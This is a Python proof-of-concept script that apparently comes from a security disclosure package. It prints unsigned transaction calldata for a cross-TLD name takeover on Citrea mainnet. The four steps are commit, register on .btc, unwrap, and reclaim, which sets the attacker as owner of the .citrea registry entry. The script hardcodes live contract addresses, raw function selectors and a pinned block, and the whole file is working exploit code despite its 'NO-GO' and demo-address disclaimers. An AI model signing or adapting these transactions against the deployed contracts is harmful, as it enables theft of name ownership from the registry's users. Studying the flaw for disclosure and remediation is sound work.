#!/usr/bin/env python3
"""Emit illustrative UNSIGNED Citrea transactions for the EX-408 cross-TLD takeover.

NO-GO package: this script builds calldata only. It never signs or broadcasts.
Defaults: label unique, attacker 0x...dEaD (demo), secret keccak(demo), isBTC=true,
resolver PublicResolver, duration 365 days. For another attacker/secret pass --attacker /
--secret via env or edit; the script prints a template marked template_only.
"""
import json, os, subprocess

RPC = os.environ.get("RPC_URL", "https://rpc.mainnet.citrea.xyz")
PIN = "17252598"
CONTROLLER = "0xa08728ca65b6b980059dB463AD2714dfffa848cf"
NW = "0xd141a197c8A68D9175C201229ae3bf5a7972e8b1"
BASEREG = "0xDB814a8C706e040F6615F37509ae3a38721577e8"
RESOLVER = "0x716342C3231A50B55522F16f55ed76B5Bf29df76"


def run(cmd):
    return subprocess.check_output(cmd, text=True).strip()


def main():
    label = os.environ.get("LABEL", "unique")
    attacker = os.environ.get("ATTACKER", "0x000000000000000000000000000000000000dEaD")
    secret = os.environ.get("SECRET_HASH_BYTES32") or run(["cast", "keccak", "EX408_DEMO_SECRET_DO_NOT_USE"])
    duration = "31536000"
    resolver = RESOLVER
    is_btc = os.environ.get("IS_BTC", "true")

    commitment = run([
        "cast", "call", CONTROLLER,
        "makeCommitment(string,address,uint256,bytes32,address,bytes[],bool,uint16,bool)(bytes32)",
        label, attacker, duration, secret, resolver, "[]", "false", "0", is_btc,
        "--block", PIN, "--rpc-url", RPC,
    ]).split()[0]
    price_out = run([
        "cast", "call", CONTROLLER,
        "rentPrice(string,uint256,bool)(uint256,uint256)",
        label, duration, is_btc, "--block", PIN, "--rpc-url", RPC,
    ]).split()
    price = price_out[0]
    commit_data = run(["cast", "calldata", "commit(bytes32)", commitment])
    register_data = run([
        "cast", "calldata",
        "register(string,address,uint256,bytes32,address,bytes[],bool,uint16,bool)",
        label, attacker, duration, secret, resolver, "[]", "false", "0", is_btc,
    ])
    labelhash = run(["cast", "keccak", label])
    lh_int = str(int(labelhash, 16))
    unwrap_data = "0x0222b979" + format(int(lh_int), "064x") + attacker.lower()[2:].rjust(64, "0") + attacker.lower()[2:].rjust(64, "0") + ("1" if is_btc == "true" else "0").rjust(64, "0")
    reclaim_data = "0xaacbefce" + format(int(lh_int), "064x") + attacker.lower()[2:].rjust(64, "0") + ("0" if is_btc == "true" else "1").rjust(64, "0")
    txs = [
        {"step": "1_commit", "chain_id": 4114, "from": attacker, "to": CONTROLLER, "value_wei": "0", "data": commit_data, "note": "wait >= minCommitmentAge (10s) before step 2"},
        {"step": "2_register", "chain_id": 4114, "from": attacker, "to": CONTROLLER, "value_wei": price, "data": register_data, "note": "pays live 365d rentPrice in cBTC; registers label on .btc"},
        {"step": "3_unwrap", "chain_id": 4114, "from": attacker, "to": NW, "value_wei": "0", "data": unwrap_data, "note": "selector 0x0222b979(uint256 labelhash,address registrant,address controller,bool isBTC)"},
        {"step": "4_reclaim", "chain_id": 4114, "from": attacker, "to": BASEREG, "value_wei": "0", "data": reclaim_data, "note": "selector 0xaacbefce(uint256 id,address owner,bool targetIsBTC); targetIsBTC=false sets .citrea Registry owner to attacker"},
    ]
    out = {
        "note": "UNSIGNED TEMPLATE — NO-GO package; no observable exit. Demo attacker/secret are public. Never put a real key in files.",
        "template_only": attacker == "0x000000000000000000000000000000000000dEaD",
        "label": label,
        "labelhash": labelhash,
        "commitment": commitment,
        "pinned_block": int(PIN),
        "transactions": txs,
    }
    print(json.dumps(out, indent=2))


if __name__ == "__main__":
    main()
